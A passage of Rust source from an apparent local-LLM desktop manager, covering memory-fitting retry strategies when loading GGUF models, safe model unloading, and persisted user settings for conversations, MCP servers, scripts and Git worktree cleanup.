                                            fit.kv.short_label()
                                        );
                                        config.lazy_engram = LazyEngram::StreamFromDisk;
                                        engram_ram_reserve = 0;
                                    }
                                    let (next_parallel, next_parallel_reserve) = if config.parallel > 1 {
                                        let spare_gpu_after_draft = spare_gpu.saturating_sub(draft_reserve);
                                        let spare_ram_after_model = hw.ram_budget.saturating_sub(
                                            ram_used
                                                .saturating_add(base_host_ram)
                                                .saturating_add(engram_ram_reserve),
                                        );
                                        let spare_for_slots = if fit.kv_in_ram || !hw.has_discrete_gpu() {
                                            spare_gpu_after_draft.min(spare_ram_after_model)
                                        } else {
                                            spare_gpu_after_draft
                                        };
                                        runtime::recommended_parallel_slots_capped(
                                            &model.model,
                                            &fit,
                                            spare_for_slots,
                                            config.parallel,
                                        )
                                    } else {
                                        (1, 0)
                                    };
                                    parallel_reserve = next_parallel_reserve;
                                    let (parallel_gpu_reserve, parallel_ram_reserve) =
                                        Self::split_parallel_reserve(fit.kv_in_ram, &hw, parallel_reserve);
                                    let model_memory = base_model_memory.saturating_add(parallel_gpu_reserve);
                                    let model_host_ram = hw.host_ram_for(
                                        model_memory,
                                        fit.ram_only_bytes().saturating_add(parallel_ram_reserve),
                                    );
                                    let extra_ram = hw.host_ram_for(
                                        mmproj_reserve
                                            .saturating_add(draft_reserve)
                                            .saturating_add(parallel_gpu_reserve),
                                        engram_ram_reserve.saturating_add(parallel_ram_reserve),
                                    );
                                    prompt_cache = model.model.prompt_cache_for_hardware(
                                        &fit,
                                        &hw,
                                        hw.ram_budget.saturating_sub(ram_used.saturating_add(extra_ram)),
                                    );
                                    if let Some(m) = models.iter_mut().find(|m| m.id == id && m.load_id == load_id) {
                                        (m.memory, m.kv_in_ram, m.kv_ram_bytes, m.ram_offload_bytes, m.ram, m.speculative, m.parallel) = (
                                            model_memory,
                                            fit.kv_in_ram,
                                            fit.kv_ram_bytes,
                                            fit.ram_offload_bytes,
                                            model_host_ram
                                                .saturating_add(engram_ram_reserve)
                                                .saturating_add(prompt_cache),
                                            speculative.label(),
                                            next_parallel,
                                        );
                                    }
                                    drop(models);
                                    config.moe_offload = if fit.ram_offload_bytes > 0 {
                                        if config.moe_offload == runtime::MoeOffload::None {
                                            runtime::MoeOffload::AutoFit
                                        } else {
                                            config.moe_offload
                                        }
                                    } else {
                                        runtime::MoeOffload::None
                                    };
                                    (
                                        config.kv,
                                        config.kv_in_ram,
                                        config.context,
                                        config.prompt_cache,
                                        config.speculative,
                                        config.parallel,
                                        config.kv_unified,
                                    ) = (
                                        fit.kv,
                                        fit.kv_in_ram,
                                        fit.context,
                                        prompt_cache,
                                        speculative,
                                        next_parallel,
                                        next_parallel > 1,
                                    );
                                    config.port = runtime::free_port()?;
                                }
                                GgufRetryAction::OffloadKvToRam => {
                                    self.loading_pids.lock().unwrap().remove(&load_id);
                                    clear_pid_if_owned();
                                    let mut models = self.models.lock().unwrap();
                                    let Some(ram_fit) =
                                        self.fit_beside_kv_in_ram(&models, &model.model, id, config.kv)
                                    else {
                                        break Err(e.context(format!(
                                            "{} ran out of GPU memory and its KV cache didn't fit in host RAM",
                                            model.model.name
                                        )));
                                    };
                                    kv_forced_ram = true;
                                    tracing::warn!(
                                        "{}: {e:#}; retrying with KV cache offloaded to host RAM (--no-kv-offload) at {} context",
                                        model.alias,
                                        format_context(ram_fit.context)
                                    );
                                    let (gpu_used, ram_used) = Self::used(&models, id);
                                    let (unloading_gpu, unloading_ram) = self.unloading_used(id);
                                    let gpu_used = gpu_used.saturating_add(unloading_gpu);
                                    let ram_used = ram_used.saturating_add(unloading_ram);
                                    let hw = self.model_hardware();
                                    fit = ram_fit;
                                    let base_model_memory = fit
                                        .required
                                        .saturating_add(mmproj_reserve)
                                        .saturating_add(draft_reserve);
                                    let base_host_ram = hw.host_ram_for(base_model_memory, fit.ram_only_bytes());
                                    if engram_ram_reserve > 0
                                        && ram_used
                                            .saturating_add(base_host_ram)
                                            .saturating_add(engram_ram_reserve)
                                            > hw.ram_budget
                                    {
                                        tracing::warn!(
                                            "{}: switching Engram shard to lazy SSD streaming to make room for RAM-offloaded KV cache",
                                            model.alias
                                        );
                                        config.lazy_engram = LazyEngram::StreamFromDisk;
                                        engram_ram_reserve = 0;
                                    }
                                    let (next_parallel, next_parallel_reserve) = if config.parallel > 1 {
                                        let spare_gpu_after_draft = hw
                                            .model_budget
                                            .saturating_sub(gpu_used.saturating_add(base_model_memory));
                                        let spare_ram_after_model = hw.ram_budget.saturating_sub(
                                            ram_used
                                                .saturating_add(base_host_ram)
                                                .saturating_add(engram_ram_reserve),
                                        );
                                        let spare_for_slots = spare_gpu_after_draft.min(spare_ram_after_model);
                                        runtime::recommended_parallel_slots_capped(
                                            &model.model,
                                            &fit,
                                            spare_for_slots,
                                            config.parallel,
                                        )
                                    } else {
                                        (1, 0)
                                    };
                                    parallel_reserve = next_parallel_reserve;
                                    let (parallel_gpu_reserve, parallel_ram_reserve) =
                                        Self::split_parallel_reserve(true, &hw, parallel_reserve);
                                    let model_memory = base_model_memory.saturating_add(parallel_gpu_reserve);
                                    let model_host_ram = hw.host_ram_for(
                                        model_memory,
                                        fit.ram_only_bytes().saturating_add(parallel_ram_reserve),
                                    );
                                    let extra_ram = hw.host_ram_for(
                                        mmproj_reserve
                                            .saturating_add(draft_reserve)
                                            .saturating_add(parallel_gpu_reserve),
                                        engram_ram_reserve.saturating_add(parallel_ram_reserve),
                                    );
                                    prompt_cache = model.model.prompt_cache_for_hardware(
                                        &fit,
                                        &hw,
                                        hw.ram_budget.saturating_sub(ram_used.saturating_add(extra_ram)),
                                    );
                                    if let Some(m) = models.iter_mut().find(|m| m.id == id && m.load_id == load_id) {
                                        (m.memory, m.kv_in_ram, m.kv_ram_bytes, m.ram_offload_bytes, m.ram, m.parallel) = (
                                            model_memory,
                                            true,
                                            fit.kv_ram_bytes,
                                            fit.ram_offload_bytes,
                                            model_host_ram
                                                .saturating_add(engram_ram_reserve)
                                                .saturating_add(prompt_cache),
                                            next_parallel,
                                        );
                                    }
                                    drop(models);
                                    config.kv_in_ram = true;
                                    config.moe_offload = runtime::MoeOffload::None;
                                    config.context = fit.context;
                                    config.prompt_cache = prompt_cache;
                                    config.parallel = next_parallel;
                                    config.kv_unified = next_parallel > 1;
                                    if config.ubatch_size.is_none() {
                                        config.ubatch_size = Some(256);
                                    }
                                    config.port = runtime::free_port()?;
                                }
                                GgufRetryAction::DropMmproj => {
                                    self.loading_pids.lock().unwrap().remove(&load_id);
                                    clear_pid_if_owned();
                                    tracing::warn!("{}: {e:#}; retrying without companion vision projector", model.alias);
                                    config.mmproj_path = None;
                                    if mmproj_reserve > 0 {
                                        mmproj_reserve = 0;
                                        let hw = self.model_hardware();
                                        let mut models = self.models.lock().unwrap();
                                        let (parallel_gpu_reserve, parallel_ram_reserve) =
                                            Self::split_parallel_reserve(fit.kv_in_ram, &hw, parallel_reserve);
                                        let base_mem = fit
                                            .required
                                            .saturating_add(draft_reserve)
                                            .saturating_add(parallel_gpu_reserve);
                                        let base_host_ram = hw.host_ram_for(
                                            base_mem,
                                            fit.ram_only_bytes().saturating_add(parallel_ram_reserve),
                                        );
                                        if let Some(m) = models.iter_mut().find(|m| m.id == id && m.load_id == load_id) {
                                            m.memory = base_mem;
                                            m.ram = base_host_ram
                                                .saturating_add(engram_ram_reserve)
                                                .saturating_add(prompt_cache);
                                        }
                                    }
                                    config.port = runtime::free_port()?;
                                }
                                GgufRetryAction::DropPle => {
                                    self.loading_pids.lock().unwrap().remove(&load_id);
                                    clear_pid_if_owned();
                                    tracing::warn!("{}: {e:#}; retrying without companion --ple Engram table", model.alias);
                                    config.ple_path = None;
                                    if model.model.lazy_bytes == 0 {
                                        config.lazy_engram = LazyEngram::None;
                                        if engram_ram_reserve > 0 {
                                            engram_ram_reserve = 0;
                                            let (_, unloading_ram) = self.unloading_used(id);
                                            let mut models = self.models.lock().unwrap_or_else(|e| e.into_inner());
                                            let (_, ram_used) = Self::used(&models, id);
                                            let ram_used = ram_used.saturating_add(unloading_ram);
                                            let hw = self.model_hardware();
                                            let (parallel_gpu_reserve, parallel_ram_reserve) =
                                                Self::split_parallel_reserve(fit.kv_in_ram, &hw, parallel_reserve);
                                            let base_mem = fit
                                                .required
                                                .saturating_add(mmproj_reserve)
                                                .saturating_add(draft_reserve)
                                                .saturating_add(parallel_gpu_reserve);
                                            let base_host_ram = hw.host_ram_for(
                                                base_mem,
                                                fit.ram_only_bytes().saturating_add(parallel_ram_reserve),
                                            );
                                            let extra_ram = hw.host_ram_for(
                                                mmproj_reserve
                                                    .saturating_add(draft_reserve)
                                                    .saturating_add(parallel_gpu_reserve),
                                                parallel_ram_reserve,
                                            );
                                            prompt_cache = model.model.prompt_cache_for_hardware(
                                                &fit,
                                                &hw,
                                                hw.ram_budget.saturating_sub(ram_used.saturating_add(extra_ram)),
                                            );
                                            config.prompt_cache = prompt_cache;
                                            if let Some(m) = models.iter_mut().find(|m| m.id == id && m.load_id == load_id) {
                                                m.memory = base_mem;
                                                m.ram = base_host_ram.saturating_add(prompt_cache);
                                            }
                                        }
                                    }
                                    config.port = runtime::free_port()?;
                                }
                                GgufRetryAction::DowngradeLazyEngram => {
                                    let next_engram = config.lazy_engram.downgrade().unwrap();
                                    self.loading_pids.lock().unwrap().remove(&load_id);
                                    clear_pid_if_owned();
                                    tracing::warn!(
                                        "{}: {e:#}; retrying Engram placement as {}",
                                        model.alias,
                                        next_engram.label().unwrap_or("default")
                                    );
                                    if next_engram != LazyEngram::KeepInRam && engram_ram_reserve > 0 {
                                        engram_ram_reserve = 0;
                                        let hw = self.model_hardware();
                                        let mut models = self.models.lock().unwrap();
                                        let (parallel_gpu_reserve, parallel_ram_reserve) =
                                            Self::split_parallel_reserve(fit.kv_in_ram, &hw, parallel_reserve);
                                        let base_mem = fit
                                            .required
                                            .saturating_add(mmproj_reserve)
                                            .saturating_add(draft_reserve)
                                            .saturating_add(parallel_gpu_reserve);
                                        let base_host_ram = hw.host_ram_for(
                                            base_mem,
                                            fit.ram_only_bytes().saturating_add(parallel_ram_reserve),
                                        );
                                        if let Some(m) = models.iter_mut().find(|m| m.id == id && m.load_id == load_id) {
                                            m.memory = base_mem;
                                            m.ram = base_host_ram.saturating_add(prompt_cache);
                                        }
                                    }
                                    config.lazy_engram = next_engram;
                                    config.port = runtime::free_port()?;
                                }
                                GgufRetryAction::DowngradeSpeculative => {
                                    let next_spec = config.speculative.downgrade().unwrap();
                                    spec_downgraded = true;
                                    if matches!(next_spec, Speculative::None) {
                                        spec_failed = true;
                                    }
                                    self.loading_pids.lock().unwrap().remove(&load_id);
                                    clear_pid_if_owned();
                                    tracing::warn!(
                                        "{}: {e:#}; retrying speculative decoding as {}",
                                        model.alias,
                                        next_spec.label().as_deref().unwrap_or("off")
                                    );
                                    if !matches!(next_spec, Speculative::Draft { model_path: Some(_), .. }) && draft_reserve > 0 {
                                        draft_reserve = 0;
                                        let (_, unloading_ram) = self.unloading_used(id);
                                        let mut models = self.models.lock().unwrap_or_else(|e| e.into_inner());
                                        let (_, ram_used) = Self::used(&models, id);
                                        let ram_used = ram_used.saturating_add(unloading_ram);
                                        let hw = self.model_hardware();
                                        let (parallel_gpu_reserve, parallel_ram_reserve) =
                                            Self::split_parallel_reserve(fit.kv_in_ram, &hw, parallel_reserve);
                                        let base_mem = fit
                                            .required
                                            .saturating_add(mmproj_reserve)
                                            .saturating_add(parallel_gpu_reserve);
                                        let base_host_ram = hw.host_ram_for(
                                            base_mem,
                                            fit.ram_only_bytes().saturating_add(parallel_ram_reserve),
                                        );
                                        let extra_ram = hw.host_ram_for(
                                            mmproj_reserve.saturating_add(parallel_gpu_reserve),
                                            engram_ram_reserve.saturating_add(parallel_ram_reserve),
                                        );
                                        prompt_cache = model.model.prompt_cache_for_hardware(
                                            &fit,
                                            &hw,
                                            hw.ram_budget.saturating_sub(ram_used.saturating_add(extra_ram)),
                                        );
                                        config.prompt_cache = prompt_cache;
                                        if let Some(m) = models.iter_mut().find(|m| m.id == id && m.load_id == load_id) {
                                            m.memory = base_mem;
                                            m.ram = base_host_ram
                                                .saturating_add(engram_ram_reserve)
                                                .saturating_add(prompt_cache);
                                        }
                                    }
                                    config.speculative = next_spec;
                                    config.port = runtime::free_port()?;
                                }
                                GgufRetryAction::GiveUp => {
                                    self.loading_pids.lock().unwrap().remove(&load_id);
                                    clear_pid_if_owned();
                                    server.stop().await;
                                    break Err(e.context(format!("see {}", log_file.display())));
                                }
                            }
                        }
                        Err(e) => {
                            self.loading_pids.lock().unwrap().remove(&load_id);
                            clear_pid_if_owned();
                            server.stop().await;
                            break Err(e.context(format!("see {}", log_file.display())));
                        }
                    }
                }
            }
        }
        .await;
        let set_state = |state: LoadState| {
            if let Some(m) = self.models.lock().unwrap().iter_mut().find(|m| m.id == id && m.load_id == load_id) {
                m.state = state;
            }
        };
        match started {
            Ok((mut server, vision_enabled)) => {
                // Unloaded or superseded while loading: don't restore or keep it.
                if !still_active() {
                    self.loading_pids.lock().unwrap().remove(&load_id);
                    clear_pid_if_owned();
                    server.stop().await;
                    self.emit_status();
                    bail!("{} was unloaded while it loaded", model.model.name);
                }
                let active_override_kv = if model.model.arch.eq_ignore_ascii_case("dory2") {
                    self.model_run_config(id).dory2_override_kv()
                } else {
                    Vec::new()
                };
                let key = server
                    .as_llama()
                    .and(slot_dir.as_ref())
                    .and_then(|_| {
                        conversations::Key::of(&model.entry_path()?, fit.kv, fit.context)
                            .map(|k| k.with_override_kv(&active_override_kv))
                    });
                let active_parallel = server.parallel_slots() as u32;
                if let (Some(llama), Some(key)) = (server.as_llama(), &key) {
                    let stage = "Restoring saved conversation…".to_string();
                    set_state(LoadState::Loading {
                        progress: Some(0.96),
                        stage: Some(stage.clone()),
                    });
                    self.bus.emit(AppEvent::LoadProgress {
                        model: id.to_string(),
                        name: model.model.name.clone(),
                        progress: 0.96,
                        stage,
                    });
                    if let Some(tokens) = self.conversations.restore(llama, id, key).await {
                        tracing::info!("{}: picked up its last conversation ({tokens} tokens)", model.alias);
                    }
                }
                // Re-check under the `running` lock so an unload during `restore()` can never
                // leave an orphaned server invisible to `self.models`.
                {
                    let mut running = self.running.lock().await;
                    if !still_active() {
                        drop(running);
                        self.loading_pids.lock().unwrap().remove(&load_id);
                        clear_pid_if_owned();
                        server.stop().await;
                        self.emit_status();
                        bail!("{} was unloaded while it loaded", model.model.name);
                    }
                    running.insert(
                        id.to_string(),
                        Running { server, model: model.model.clone(), key, vision_enabled },
                    );
                    self.loading_pids.lock().unwrap().remove(&load_id);
                    self.last_activity.lock().unwrap().insert(id.to_string(), Instant::now());
                    if let Some(m) = self.models.lock().unwrap().iter_mut().find(|m| m.id == id && m.load_id == load_id) {
                        m.parallel = active_parallel;
                        m.state = LoadState::Running { context: fit.context };
                    }
                }
                self.sync_upstreams().await;
                cancel_guard.armed = false;
                self.emit_status();
                self.settings.lock().unwrap().last_model = Some(id.to_string());
                if let Err(e) = self.save_settings() {
                    tracing::warn!("saving last_model setting: {e:#}");
                }
                self.sync_judge().await;
                if self.settings.lock().unwrap().configure_opencode
                    && let Err(e) = self.setup_opencode()
                {
                    tracing::warn!("OpenCode setup: {e:#}");
                }
                Ok(())
            }
            Err(e) => {
                cancel_guard.armed = false;
                self.loading_pids.lock().unwrap().remove(&load_id);
                set_state(LoadState::Failed { error: format!("{e:#}") });
                self.emit_status();
                Err(e)
            }
        }
    }

    /// Unloads `id` (or, with `None`, every model), freeing its memory.
    pub async fn unload_model(&self, id: Option<&str>) {
        let _ = self.unload_model_inner(id).await;
    }

    /// Unloads `id` (or, with `None`, every model), returning how many running servers were stopped.
    async fn unload_model_inner(&self, id: Option<&str>) -> usize {
        // Hold `self.running` across removing from `self.models` (matching `load_model`'s
        // `running -> models` lock order) so a concurrent `load_model` finishing `restore()`
        // can never insert an orphaned server after `unload_model` drains `running`.
        let (stopping, cancelling_loads, unload_senders) = {
            let mut running = self.running.lock().await;
            let ids: Vec<String> = running
                .keys()
                .filter(|k| id.is_none_or(|id| id == k.as_str()))
                .cloned()
                .collect();
            let stopping: Vec<(String, Running)> = ids
                .into_iter()
                .filter_map(|k| running.remove(&k).map(|r| (k, r)))
                .collect();
            let mut unload_senders: HashMap<String, tokio::sync::watch::Sender<bool>> = HashMap::new();
            let cancelling_loads: Vec<(String, u64)> = {
                let mut models = self.models.lock().unwrap();
                let mut unloading = self.unloading_models.lock().unwrap();
                for (model_id, _) in &stopping {
                    let (gpu_mem, ram_mem) = models
                        .iter()
                        .find(|m| m.id == *model_id)
                        .map(|m| (m.memory, m.ram))
                        .unwrap_or((0, 0));
                    let (tx, rx) = tokio::sync::watch::channel(false);
                    unloading.insert(model_id.clone(), (gpu_mem, ram_mem, rx));
                    unload_senders.insert(model_id.clone(), tx);
                }
                let mut cancelling = Vec::new();
                for m in models.iter().filter(|m| id.is_none_or(|id| id == m.id)) {
                    let is_stopping = stopping.iter().any(|(k, _)| k == &m.id);
                    if !is_stopping && matches!(m.state, LoadState::Loading { .. }) {
                        if !unloading.contains_key(&m.id) {
                            let (tx, rx) = tokio::sync::watch::channel(false);
                            unloading.insert(m.id.clone(), (m.memory, m.ram, rx));
                            unload_senders.insert(m.id.clone(), tx);
                        }
                        cancelling.push((m.id.clone(), m.load_id));
                    }
                }
                models.retain(|m| id.is_some_and(|id| id != m.id));
                cancelling
            };
            (stopping, cancelling_loads, unload_senders)
        };
        struct UnloadCleanupGuard<'a> {
            app: &'a App,
            senders: HashMap<String, tokio::sync::watch::Sender<bool>>,
        }
        impl UnloadCleanupGuard<'_> {
            fn finish(&mut self, model_id: &str) {
                self.app.unloading_models.lock().unwrap_or_else(|e| e.into_inner()).remove(model_id);
                if let Some(tx) = self.senders.remove(model_id) {
                    let _ = tx.send(true);
                }
            }
        }
        impl Drop for UnloadCleanupGuard<'_> {
            fn drop(&mut self) {
                if self.senders.is_empty() {
                    return;
                }
                let mut unloading = self.app.unloading_models.lock().unwrap_or_else(|e| e.into_inner());
                for (model_id, tx) in self.senders.drain() {
                    unloading.remove(&model_id);
                    let _ = tx.send(true);
                }
            }
        }
        let mut unload_guard = UnloadCleanupGuard {
            app: self,
            senders: unload_senders,
        };
        self.last_activity.lock().unwrap_or_else(|e| e.into_inner()).retain(|k, _| id.is_some_and(|id| id != k));
        self.active_calls.lock().unwrap_or_else(|e| e.into_inner()).retain(|k, _| id.is_some_and(|id| id != k));
        // Detach removed servers from GuardServer upstreams and refresh UI immediately so no
        // new requests route to a draining port and client-disconnect cancellation cannot leave
        // GuardServer pointing at a dead server.
        self.sync_upstreams().await;
        self.emit_status();
        for (model_id, load_id) in cancelling_loads {
            let pid = self
                .loading_pids
                .lock()
                .unwrap_or_else(|e| e.into_inner())
                .remove(&load_id);
            if let Some(pid) = pid {
                self.remove_pid_if_matching(&Self::model_file_key(&model_id), Some(pid));
                terminate_loading_pid(pid, None).await;
            }
            unload_guard.finish(&model_id);
        }
        let stopped_count = stopping.len();
        for (model_id, mut running) in stopping {
            self.save_conversation(&model_id, &running).await;
            self.remove_pid_if_matching(&Self::model_file_key(&model_id), running.server.pid());
            running.server.stop().await;
            unload_guard.finish(&model_id);
        }
        self.sync_upstreams().await;
        self.sync_judge().await;
        self.emit_status();
        stopped_count
    }

    /// Saves a model's conversation before it stops, if conversations are saved (llama-server only).
    async fn save_conversation(&self, id: &str, running: &Running) {
        let Some(llama) = running.server.as_llama() else { return };
        let Some(key) = &running.key else { return };
        if !self.settings.lock().unwrap().save_conversations {
            return;
        }
        match self
            .conversations
            .save(llama, id, key, |tokens| running.model.saved_bytes(tokens, key.kv))
            .await
        {
            Ok(Some(saved)) => tracing::info!(
                "{}: saved its conversation ({} tokens, {} MB)",
                llama.alias,
                saved.tokens,
                saved.bytes / 1_000_000
            ),
            Ok(None) => {}
            Err(e) => tracing::warn!("{}: saving its conversation: {e:#}", llama.alias),
        }
    }

    /// Clears all saved conversation / prefix caches across `llama.cpp`, Splash, and Basalt.
    pub fn clear_conversation_caches(&self) {
        self.conversations.clear();
        let splash_cache = self.paths.splash_prefix_cache();
        if splash_cache.exists() {
            let _ = std::fs::remove_dir_all(&splash_cache);
        }
        let basalt_cache = self.paths.basalt_cache_dir();
        if basalt_cache.exists() {
            let _ = std::fs::remove_dir_all(&basalt_cache);
        }
    }

    /// Turns saving conversations on or off; off deletes the saved ones.
    pub fn set_save_conversations(&self, enabled: bool) -> anyhow::Result<()> {
        self.settings.lock().unwrap().save_conversations = enabled;
        self.save_settings()?;
        if !enabled {
            self.clear_conversation_caches();
        }
        Ok(())
    }

    /// Toggles sharing local file paths alongside dragged & dropped images.
    pub fn set_include_image_paths(&self, enabled: bool) -> anyhow::Result<()> {
        self.settings.lock().unwrap().include_image_paths = enabled;
        self.save_settings()
    }

    /// Current policy for automatically resizing oversized image attachments.
    pub fn image_resize_policy(&self) -> ImageResizePolicy {
        self.settings.lock().unwrap().image_resize_policy
    }

    /// Sets and persists the automatic oversized image resizing policy.
    pub fn set_image_resize_policy(&self, policy: ImageResizePolicy) -> anyhow::Result<()> {
        self.settings.lock().unwrap().image_resize_policy = policy;
        self.save_settings()
    }

    /// Computes the effective maximum long-edge pixel dimension for automatic image resizing
    /// given the app's [`ImageResizePolicy`] and optional project `.entropy/config.toml`.
    pub fn effective_image_max_dimension(&self, project_root: Option<&std::path::Path>) -> Option<u32> {
        let policy = self.image_resize_policy();
        match policy {
            ImageResizePolicy::Auto => project_root
                .map(|root| {
                    crate::agent::load_project_entropy_config(root)
                        .config
                        .effective_image_max_dimension()
                })
                .unwrap_or(Some(entropy::DEFAULT_IMAGE_MAX_DIMENSION)),
            ImageResizePolicy::Compact1024 => Some(1_024),
            ImageResizePolicy::Original => None,
        }
    }

    /// Preferred code editor app name (`None` = auto-pick first installed editor).
    pub fn default_editor(&self) -> Option<String> {
        self.settings.lock().unwrap().default_editor.clone()
    }

    /// Sets and persists the default code editor for opening files from chat.
    pub fn set_default_editor(&self, editor: Option<String>) -> anyhow::Result<()> {
        self.settings.lock().unwrap().default_editor = editor.filter(|s| !s.trim().is_empty());
        self.save_settings()
    }

    /// Global custom instructions appended to the built-in agent's system prompt.
    pub fn custom_system_prompt(&self) -> String {
        self.settings.lock().unwrap().custom_system_prompt.clone()
    }

    /// Global master switch for MCP servers (off by default).
    pub fn mcp_enabled(&self) -> bool {
        self.settings.lock().unwrap().mcp_enabled
    }

    /// Enables or disables MCP servers globally across all projects and invalidates warm caches.
    pub fn set_mcp_enabled(&self, enabled: bool) -> anyhow::Result<()> {
        self.settings.lock().unwrap().mcp_enabled = enabled;
        self.save_settings()?;
        self.chats.invalidate_all_mcp();
        self.bus.emit(AppEvent::Projects);
        Ok(())
    }

    /// Toggles a named MCP server on or off for `project_id` (and enables the global MCP master
    /// switch automatically when turning a server on from the Chat `+` quick menu).
    pub fn toggle_project_mcp_server(
        &self,
        project_id: &str,
        server_name: &str,
        enable: bool,
    ) -> anyhow::Result<()> {
        {
            let mut s = self.settings.lock().unwrap();
            if enable {
                s.mcp_enabled = true;
            }
            if let Some(proj) = s.projects.iter_mut().find(|p| p.id == project_id) {
                proj.mcp_off.retain(|m| m != server_name);
                if !enable {
                    proj.mcp_off.push(server_name.to_string());
                }
            }
        }
        self.save_settings()?;
        self.chats.invalidate_mcp_project(project_id);
        self.bus.emit(AppEvent::Projects);
        Ok(())
    }

    /// Saves global custom instructions for the built-in agent.
    pub fn set_custom_system_prompt(&self, prompt: String) -> anyhow::Result<()> {
        self.settings.lock().unwrap().custom_system_prompt = prompt.trim().to_string();
        self.save_settings()
    }

    /// Global quick-run shell commands shown in the Chat header `▶ Run` menu across all projects.
    pub fn global_scripts(&self) -> Vec<superviser_core::project::ProjectScript> {
        self.settings.lock().unwrap().global_scripts.clone()
    }

    /// Saves global quick-run shell commands after trimming and deduplicating.
    pub fn set_global_scripts(
        &self,
        mut scripts: Vec<superviser_core::project::ProjectScript>,
    ) -> anyhow::Result<Vec<superviser_core::project::ProjectScript>> {
        superviser_core::project::normalize_project_scripts(&mut scripts);
        self.settings.lock().unwrap().global_scripts = scripts.clone();
        self.save_settings()?;
        Ok(scripts)
    }

    /// Number of days an archived/settled thread keeps its linked Git worktree before automatic
    /// cleanup (`Some(7)` by default; `None` disables automatic cleanup).
    pub fn worktree_auto_cleanup_days(&self) -> Option<u32> {
        self.settings
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .worktree_auto_cleanup_days
            .filter(|&d| d > 0)
    }

    /// Configures how many days archived/settled threads retain linked Git worktrees (`None` = Off).
    pub fn set_worktree_auto_cleanup_days(&self, days: Option<u32>) -> anyhow::Result<()> {
        let normalized = days.filter(|&d| d > 0).map(|d| d.min(365));
        self.settings
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .worktree_auto_cleanup_days = normalized;
        self.save_settings()
    }

    /// Whether automatic worktree cleanup skips worktrees with uncommitted or unpushed changes.
    pub fn worktree_cleanup_skip_dirty(&self) -> bool {
        self.settings
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .worktree_cleanup_skip_dirty
    }

    /// Sets whether automatic worktree cleanup skips dirty/unpushed worktrees.
    pub fn set_worktree_cleanup_skip_dirty(&self, skip_dirty: bool) -> anyhow::Result<()> {
        self.settings
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .worktree_cleanup_skip_dirty = skip_dirty;
        self.save_settings()
    }

    /// Summarizes disk usage and cleanup eligibility across all Agent Superviser Git worktrees.
    /// Intended to be called from `spawn_blocking` since it walks worktree directories on disk.
    pub fn worktree_storage_summary(&self) -> WorktreeStorageSummary {
        let now = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_secs())
            .unwrap_or(0);
        let retention_secs = self
            .worktree_auto_cleanup_days()
            .map(|d| u64::from(d) * 86_400);
        let archived_map = self
            .archived_chats
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .clone();
        let all_wts = self.all_chat_worktrees();

        let mut summary = WorktreeStorageSummary::default();
        let mut tracked_canons: HashSet<PathBuf> = HashSet::new();
        for (pid, sid, wt) in &all_wts {
            if wt.path.exists() {
                if let Ok(canon) = std::fs::canonicalize(&wt.path) {
                    tracked_canons.insert(canon);
                }
                summary.total_worktrees += 1;
                summary.total_bytes = summary
                    .total_bytes
                    .saturating_add(crate::git::directory_disk_usage_bytes(&wt.path));
            }
            let key = format!("{pid}/{sid}");
            if let Some(&archived_at) = archived_map.get(&key) {
                summary.archived_worktrees += 1;
                if let Some(limit) = retention_secs
                    && now.saturating_sub(archived_at) >= limit
                {
                    summary.eligible_for_cleanup += 1;
                }
            }
        }

        let wt_dir = self.paths.worktrees_dir();
        for canon in Self::collect_orphan_worktree_dirs(&wt_dir, &tracked_canons) {
            summary.orphaned_dirs += 1;
            summary.total_bytes = summary
                .total_bytes
                .saturating_add(crate::git::directory_disk_usage_bytes(&canon));
        }

        summary
    }

    /// Splits extra `--parallel` slot reserve bytes between `(gpu_bytes, ram_only_bytes)`.
    /// On discrete GPUs with `--no-kv-offload`, extra slots' KV caches live in host RAM rather
    /// than GPU VRAM; on unified-memory Macs and GPU-resident KV machines, they come out of the
    /// GPU/unified budget.
    fn split_parallel_reserve(kv_in_ram: bool, hw: &Hardware, reserve: u64) -> (u64, u64) {
        if kv_in_ram && hw.has_discrete_gpu() {
            (0, reserve)
        } else {
            (reserve, 0)
        }
    }

    /// Returns the active concurrent inference slot count (`--parallel N`) for the specified
    /// running model (matched by id or alias, or the first running model when `None`), falling
    /// back to `1`.
    pub fn running_parallel_slots(&self, model_id_or_alias: Option<&str>) -> usize {
        self.model_concurrency_info(model_id_or_alias).1
    }

    /// Returns `(active_calls, parallel_slots)` for the specified running model (matched by id or
    /// alias, or the first running model when `None`), falling back to `(0, 1)`.
    pub fn model_concurrency_info(&self, model_id_or_alias: Option<&str>) -> (usize, usize) {
        let picked = {
            let models = self.models.lock().unwrap_or_else(|e| e.into_inner());
            match model_id_or_alias {
                Some(target) => models
                    .iter()
                    .find(|m| {
                        matches!(m.state, LoadState::Running { .. })
                            && (m.id == target || m.alias.eq_ignore_ascii_case(target))
                    })
                    .or_else(|| {
                        models
                            .iter()
                            .find(|m| matches!(m.state, LoadState::Running { .. }))
                    }),
                None => models
                    .iter()
                    .find(|m| matches!(m.state, LoadState::Running { .. })),
            }
            .map(|m| (m.id.clone(), m.parallel.max(1) as usize))
        };
        let Some((id, slots)) = picked else {
            return (0, 1);
        };
        let active = self
            .active_calls
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .get(&id)
            .copied()
            .unwrap_or(0);
        (active, slots)
    }

    fn is_tracked_worktree_or_ancestor(canon: &Path, tracked_canons: &HashSet<PathBuf>) -> bool {
        tracked_canons
            .iter()
            .any(|t| t == canon || t.starts_with(canon) || canon.starts_with(t))
    }

    /// Enumerates orphaned leaf worktree directories inside `worktrees_dir`.
    ///
    /// Linked worktrees are created two levels deep (`<worktrees_dir>/<project_slug>/<folder_name>`).
    /// Level-1 `<project_slug>` containers are descended into rather than treated as orphans so
    /// active/dirty worktrees inside a project container can never be recursively deleted.
    fn collect_orphan_worktree_dirs(
        worktrees_dir: &Path,
        tracked_canons: &HashSet<PathBuf>,
    ) -> Vec<PathBuf> {
        let mut orphans = Vec::new();
        let Ok(entries) = std::fs::read_dir(worktrees_dir) else {
            return orphans;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            let Ok(ft) = entry.file_type() else {
                continue;
            };
            if ft.is_symlink() || !ft.is_dir() {
                continue;
            }
            let Ok(canon) = std::fs::canonicalize(&path) else {
                continue;
            };
            // Legacy flat worktree directly under `worktrees_dir/` (contains `.git`).
            if canon.join(".git").exists() {
